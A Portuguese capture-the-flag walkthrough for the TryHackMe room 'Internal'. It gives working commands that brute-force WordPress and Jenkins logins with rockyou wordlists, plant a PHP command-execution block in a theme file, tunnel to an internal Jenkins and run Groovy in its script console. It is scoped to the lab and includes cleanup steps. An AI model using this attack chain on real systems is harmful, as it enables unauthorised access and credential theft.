# Internal

- Sala: [TryHackMe - Internal](https://tryhackme.com/room/internal)
- Categoria: exploração web e sistemas
- Técnicas: enumeração WordPress, editor de tema, SSH, túnel local e console Groovy do Jenkins.

## Preparação

Leia o escopo da sala, inicie somente a **Lab Machine** e conecte a Kali local à VPN. Use o IP atribuído à sua instância. O nome `internal.thm` deve apontar para esse IP durante os testes:

```bash
export IP='<IP_DA_LAB>'
echo "$IP internal.thm" | sudo tee -a /etc/hosts
nmap -Pn -sV -p 22,80 "$IP"
curl -sI http://internal.thm/blog/
```

A instância analisada tinha SSH na porta 22 e Apache na 80. O caminho `/blog/` hospeda o WordPress. Os arquivos auxiliares deste guia usam Python 3, `requests` e `beautifulsoup4` (`python3 -m pip install requests beautifulsoup4`, em um ambiente virtual se necessário).

## Tarefa 1, pergunta 1 - I understand the scope of work

Leia o *Pre-engagement Briefing* na sala e marque **Check**. Não há flag para inserir nessa pergunta. Mantenha os testes dentro da máquina atribuída e dos serviços internos que ela expõe.

Resposta: sem resposta; clicar **Check**.

## Tarefa 2, pergunta 1 - User.txt Flag

Enumere o WordPress antes de tentar acesso. A API REST informa o usuário administrativo; o XML-RPC responde na instalação verificada:

```bash
curl -s http://internal.thm/blog/index.php/wp-json/wp/v2/users
curl -sI http://internal.thm/blog/xmlrpc.php
```

Prepare uma lista pequena a partir de `rockyou.txt` e teste-a pelo XML-RPC com o WPScan. Na instância resolvida, a senha do administrador estava entre as primeiras 10 mil entradas da lista e o login foi confirmado em `/blog/wp-login.php`. Caso o WPScan não esteja instalado, use o gerenciador de pacotes da Kali. Os comandos abaixo não exibem a senha no guia:

```bash
head -n 10000 /usr/share/wordlists/rockyou.txt > /tmp/internal-rockyou-10k.txt
wpscan --url http://internal.thm/blog/ --usernames admin \
  --passwords /tmp/internal-rockyou-10k.txt --password-attack xmlrpc \
  --max-threads 30 --no-update --no-banner
```

Com a credencial encontrada, autentique-se no painel e abra **Appearance > Theme Editor**. O tema ativo é `twentyseventeen`. O arquivo `archive.php` aceita edição pelo painel. O [auxiliar do WordPress](scripts/internal_wp_editor.py) automatiza o formulário, salva uma cópia local do arquivo original e acrescenta um bloco PHP que executa um comando recebido em `cmd`:

```bash
python3 scripts/internal_wp_editor.py inject --base http://internal.thm/blog
python3 scripts/internal_wp_editor.py exec --base http://internal.thm/blog --command 'id'
python3 scripts/internal_wp_editor.py exec --base http://internal.thm/blog \
  --command 'cat /opt/wp-save.txt'
```

O auxiliar solicita a senha administrativa sem incluí-la na linha de comando. A primeira execução deve retornar o usuário `www-data`; o arquivo `/opt/wp-save.txt` contém uma conta local e sua senha. Entre por SSH com essa conta e leia o arquivo da pergunta:

```bash
ssh <USUARIO_ENCONTRADO>@"$IP"
cat ~/user.txt
cat ~/jenkins.txt
```

Guarde também o endereço do Jenkins informado em `~/jenkins.txt`; ele será usado na próxima pergunta.

Resposta: `THM{int...}`

## Tarefa 2, pergunta 2 - Root.txt Flag

O arquivo `~/jenkins.txt` aponta para o Jenkins em `172.17.0.2:8080`, acessível a partir do host por SSH. Deixe um túnel local aberto na Kali para alcançar esse serviço sem abrir novas portas no laboratório:

```bash
ssh -N -L 127.0.0.1:18080:172.17.0.2:8080 <USUARIO_ENCONTRADO>@"$IP"
# Em outro terminal:
curl -sI http://127.0.0.1:18080/login
```

O login do Jenkins usa o usuário `admin`. No laboratório verificado, sua senha estava entre as primeiras 500 linhas de `rockyou.txt`. O [auxiliar do Jenkins](scripts/internal_jenkins.py) testa essas entradas no formulário `j_acegi_security_check` e confirma a abertura de `/script` quando encontra a senha:

```bash
head -n 500 /usr/share/wordlists/rockyou.txt > /tmp/internal-rockyou-500.txt
python3 scripts/internal_jenkins.py guess \
  --url http://127.0.0.1:18080 --wordlist /tmp/internal-rockyou-500.txt
```

Com a senha encontrada, o mesmo auxiliar abre uma sessão autenticada, busca o crumb CSRF e executa uma expressão Groovy no console. Leia apenas a nota de encaminhamento do laboratório:

```bash
python3 scripts/internal_jenkins.py run --url http://127.0.0.1:18080 \
  --script "println(new File('/opt/note.txt').text)"
```

A nota contém outra credencial local. Use-a para entrar como `root` **na Lab Machine atribuída** e leia `/root/root.txt`:

```bash
ssh root@"$IP"
cat /root/root.txt
```

Envie a flag à sala. Depois, encerre a sessão SSH e o túnel, use `python3 scripts/internal_wp_editor.py restore --base http://internal.thm/blog` se a máquina ainda estiver ativa e encerre a Lab Machine. Remova as listas temporárias, o backup local do tema e a linha adicionada a `/etc/hosts`.

Resposta: `THM{d0c...}`

## Arquivos auxiliares

- [internal_wp_editor.py](scripts/internal_wp_editor.py): autentica no WordPress, faz backup e edição temporária do tema, envia comandos de verificação e restaura o arquivo original.
- [internal_jenkins.py](scripts/internal_jenkins.py): testa a lista curta no login do Jenkins e executa a leitura pontual da nota pelo console Groovy autenticado.
